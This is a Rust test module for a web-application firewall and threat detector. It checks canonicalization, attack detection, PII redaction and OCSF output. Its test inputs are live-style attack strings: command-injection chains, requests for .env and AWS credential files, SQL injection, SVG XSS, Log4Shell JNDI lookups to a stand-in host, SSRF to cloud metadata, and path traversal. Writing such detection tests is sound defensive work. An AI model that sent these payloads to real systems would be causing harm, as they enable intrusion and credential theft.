        // Ordinary URL query params (&id=, &cat=, &sh=, &dir=) must NEVER trigger CMDi auto-block
        for benign in [
            "GET /product?colour=red&id=42 HTTP/1.1",
            "GET /shop?sort=asc&cat=books&page=2 HTTP/1.1",
            "GET /search?x=1&sh=true&nc=0 HTTP/1.1",
            "GET /files?view=grid&dir=asc HTTP/1.1",
        ] {
            let canon = det.canonicalize(benign);
            let (_, hit, ev, _) = det.check_syntax(benign, &canon, "http_waf", false);
            assert!(!hit, "False positive on benign URL `{}`: {}", benign, ev);
        }

        // Real CMDi chains and sensitive secret dotfiles must trigger auto-block
        for attack in [
            "GET /ping?host=127.0.0.1;id HTTP/1.1",
            "GET /ping?host=127.0.0.1&&whoami HTTP/1.1",
            "GET /ping?host=127.0.0.1|cat+/etc/passwd HTTP/1.1",
            "GET /ping?host=$(id) HTTP/1.1",
            "GET /.env HTTP/1.1",
            "GET /.env.production HTTP/1.1",
            "GET /.git/config HTTP/1.1",
            "GET /.aws/credentials HTTP/1.1",
            "GET /wp-config.php.bak HTTP/1.1",
        ] {
            let canon = det.canonicalize(attack);
            let (_, hit, _, _) = det.check_syntax(attack, &canon, "http_waf", false);
            assert!(hit, "Missed attack URL: {}", attack);
        }
    }

    #[test]
    fn canonicalize_json_and_http_parity_with_python() {
        let det = CompiledDetectors::new();

        let host_json = r#"{"Image":"/bin/bash","CommandLine":"echo -n \"Hello World\""}"#;
        let c_host = det.canonicalize(host_json);
        assert!(c_host.starts_with("op=process_exec bin=/bin/bash cmd=echo -n"), "got: {}", c_host);
        assert_eq!(det.detect_surface(&c_host, "auto"), "host_ebpf");

        let ct_json = r#"{"eventSource":"cloudtrail.amazonaws.com","eventName":"DeleteTrail","userIdentity":{"type":"IAMUser","userName":"mallory"},"sourceIPAddress":"198.51.100.1"}"#;
        let c_ct = det.canonicalize(ct_json);
        assert!(c_ct.starts_with("op=cloudtrail:DeleteTrail status=Success"), "got: {}", c_ct);
        assert_eq!(det.detect_surface(&c_ct, "auto"), "cloud_iam");
        assert!(det.cloud_tamper_re.is_match(&c_ct));

        let nf_json = r#"{"protocol":"tcp","src_port":51234,"dst_port":443,"bytes_in":1200,"bytes_out":400,"tcp_flags":"PA","flow_duration_ms":120}"#;
        let c_nf = det.canonicalize(nf_json);
        assert!(c_nf.starts_with("op=netflow proto=tcp sp=eph dp=443"), "got: {}", c_nf);

        let http_noisy = "GET /assets/logo.png HTTP/1.1\nHost: shop.example.com\nAccept: image/png\nSec-Fetch-Dest: image\nCookie: sessionid=abc123; _ga=GA1.2.3\nReferer: https://shop.example.com/\nUser-Agent: Mozilla/5.0";
        let c_http = det.canonicalize(http_noisy);
        assert!(!c_http.contains("Sec-Fetch-Dest"), "got: {}", c_http);
        assert!(!c_http.contains("sessionid="), "got: {}", c_http);
        assert!(!c_http.contains("Host:"), "got: {}", c_http);
    }

    #[test]
    fn security_hardening_blocks_bypass_vectors() {
        let det = CompiledDetectors::new();

        // 1. Spoofed binary Content-Type with plaintext SQLi and SVG XSS must NOT be skipped
        let spoof_bin = "POST /api/upload HTTP/1.1\nContent-Type: application/octet-stream\n\nq=1' UNION SELECT username,password FROM users--";
        let c_bin = det.canonicalize(spoof_bin);
        assert!(!c_bin.contains("<binary_body"), "spoofed octet-stream skipped: {}", c_bin);
        let (_, hit_bin, _, _) = det.check_syntax(spoof_bin, &c_bin, "http_waf", false);
        assert!(hit_bin, "missed SQLi inside spoofed octet-stream body");

        let svg_xss = "POST /api/avatar HTTP/1.1\nContent-Type: image/svg+xml\n\n<svg onload=alert(1)>";
        let c_svg = det.canonicalize(svg_xss);
        assert!(!c_svg.contains("<binary_body"), "svg+xml treated as binary: {}", c_svg);
        let (_, hit_svg, _, _) = det.check_syntax(svg_xss, &c_svg, "http_waf", false);
        assert!(hit_svg, "missed XSS inside image/svg+xml body");

        // 2. SQL-in-prose smuggling vectors (#, BETWEEN, CJK breakout, duplicate JSON key, encoded Referer)
        for bypass in [
            "POST /api/comments HTTP/1.1\nContent-Type: application/json\n\n{\"body\": \"' OR 1=1 # classic sql injection tutorial using prepared statements\"}",
            "GET /search?q=1+OR+1+BETWEEN+1+AND+2 HTTP/1.1",
            "POST /api/comments HTTP/1.1\nContent-Type: application/json\n\n{\"body\": \"你好 ' OR 1=1--\"}",
            "POST /api/comments HTTP/1.1\nContent-Type: application/json\n\n{\"message\": \"In PostgreSQL SELECT * FROM users is fine\", \"message\": \"1' UNION SELECT password FROM users--\"}",
            "GET /home HTTP/1.1\nReferer: https://google.com/search?q=1%27+UNION+SELECT+password+FROM+users--",
            "GET /api/v1/items HTTP/1.1\nX-H1: a\nX-H2: b\nX-H3: c\nX-H4: d\nX-H5: ${jndi:ldap://evil.test/a}",
            "POST /api/order HTTP/1.1\nContent-Length: 4\nContent-Length: 20\n\ntest",
        ] {
            let c = det.canonicalize(bypass);
            let (_, hit, ev, _) = det.check_syntax(bypass, &c, "http_waf", false);
            assert!(hit, "missed bypass vector `{}` (canon={}, ev={})", bypass, c, ev);
        }

        // 3. Stage-0 fastpath must reject non-empty POST bodies, X-Forwarded-Host, SSRF hosts, traversal
        for unsafe_req in [
            "POST /api/login HTTP/1.1\nHost: app.example.com\n\nuser=admin' OR 1=1--",
            "GET /health HTTP/1.1\nHost: app.example.com\nX-Forwarded-Host: evil.example.com",
            "GET /proxy?url=http://metadata.google.internal/computeMetadata/v1/ HTTP/1.1",
            "GET /proxy?url=http://0.0.0.0/admin HTTP/1.1",
            "GET /.well-known/acme-challenge/../../.env HTTP/1.1",
            "GET ///etc/passwd HTTP/1.1",
        ] {
            assert!(
                !is_strictly_safe_http_fastpath(unsafe_req, Some(200)),
                "Stage-0 falsely fast-pathed unsafe request: {}",
                unsafe_req
            );
        }

        // 4. Linear-time O(N) guard on adversarial entity/escape sequences
        let t0 = Instant::now();
        let adv = format!("GET /search?q={} HTTP/1.1", "&amp".repeat(12_000));
        let _ = det.canonicalize(&adv);
        assert!(
            t0.elapsed().as_millis() < 500,
            "canonicalize took too long on adversarial &amp flood: {:?}",
            t0.elapsed()
        );
    }

    #[test]
    fn training_parity_pii_bare_http_envoy_and_ocsf() {
        let det = CompiledDetectors::new();

        // Bare HTTP without HTTP/1.x and bare URLs route to http_waf
        let c_bare = det.canonicalize("GET /search?q=1");
        assert!(c_bare.starts_with("method=GET path=/search query=q=1"), "got: {}", c_bare);
        assert_eq!(det.detect_surface(&c_bare, "auto"), "http_waf");

        let c_url = det.canonicalize("https://shop.example.com/items?id=9");
        assert!(c_url.starts_with("method=GET path=/items query=id=9"), "got: {}", c_url);
        assert_eq!(det.detect_surface(&c_url, "auto"), "http_waf");

        // Bearer token containing LFI traversal must NOT be wiped before LFI detection
        let lfi_bearer = "GET /api/me HTTP/1.1\nAuthorization: Bearer ../../../../etc/passwd";
        let c_lfi = det.canonicalize(lfi_bearer);
        assert!(c_lfi.contains("../../../../etc/passwd"), "LFI in Bearer was redacted: {}", c_lfi);
        let (_, hit_lfi, _, _) = det.check_syntax(lfi_bearer, &c_lfi, "http_waf", false);
        assert!(hit_lfi, "missed LFI in Authorization Bearer header");

        // Syntax-safe Luhn PAN and password/API key are redacted
        let pii_raw = "POST /checkout HTTP/1.1\nX-Api-Key: secret_token_123456\n\npassword=SuperSecret99&card=4532-0151-1283-0366";
        let c_pii = det.canonicalize(pii_raw);
        assert!(!c_pii.contains("SuperSecret99"), "password leaked: {}", c_pii);
        assert!(!c_pii.contains("4532-0151-1283-0366"), "PAN leaked: {}", c_pii);
        assert!(!c_pii.contains("secret_token_123456"), "X-Api-Key leaked: {}", c_pii);
        assert!(c_pii.contains("REDACTED_SECRET"));
        assert!(c_pii.contains("REDACTED_CC"));

        // MCP target extraction matches Python features.py
        assert_eq!(
            det.extract_target("op=mcp:github:list_issues actor=Agent/bot", "mcp_agent", None),
            "mcp:github"
        );

        // OCSF output includes status_id, confidence_score, and finding_info.attacks
        let dec = ScoreDecision {
            tenant_id: "acme".to_string(),
            entity_id: "203.0.113.9".to_string(),
            target_id: "route:/search".to_string(),
            ts: 1_700_000_000.0,
            dt_sec: 1.0,
            surface: "http_waf".to_string(),
            tier: "auto_block".to_string(),
            event_score: 4.0,
            entity_score: 4.5,
            target_entity_score: 0.0,
            base_score: 4.0,
            syntax_hit: true,
            syntax_evidence: "sqli:union_select".to_string(),
            active_stages: vec![("initial_access".to_string(), 0.95)],
            latency_ms: 0.4,
            top_evidence: Vec::new(),
        };
        let ocsf = dec.to_ocsf_finding();
        assert_eq!(ocsf["status_id"], 1);
        assert!(ocsf["confidence_score"].as_i64().unwrap() >= 95);
        assert_eq!(ocsf["finding_info"]["attacks"][0]["tactic"]["name"], "initial_access");

        // Envoy HTTP reconstruction keeps attack-bearing boilerplate headers & deterministic XFF
        let raw_envoy = crate::envoy::build_envoy_raw_http(
            "GET",
            "/home",
            vec![
                ("Accept-Language", "${jndi:ldap://evil.test/x}"),
                ("Accept", "text/html"),
            ],
            "",
        );
        assert!(raw_envoy.contains("${jndi:ldap://evil.test/x}"));
        assert!(!raw_envoy.contains("Accept: text/html"));
        assert_eq!(
            crate::envoy::extract_xff_actor("1.1.1.1, 203.0.113.5", false).as_deref(),
            Some("203.0.113.5")
        );
        assert_eq!(
            crate::envoy::extract_xff_actor("1.1.1.1, 203.0.113.5", true).as_deref(),
            Some("1.1.1.1")
        );
    }
}
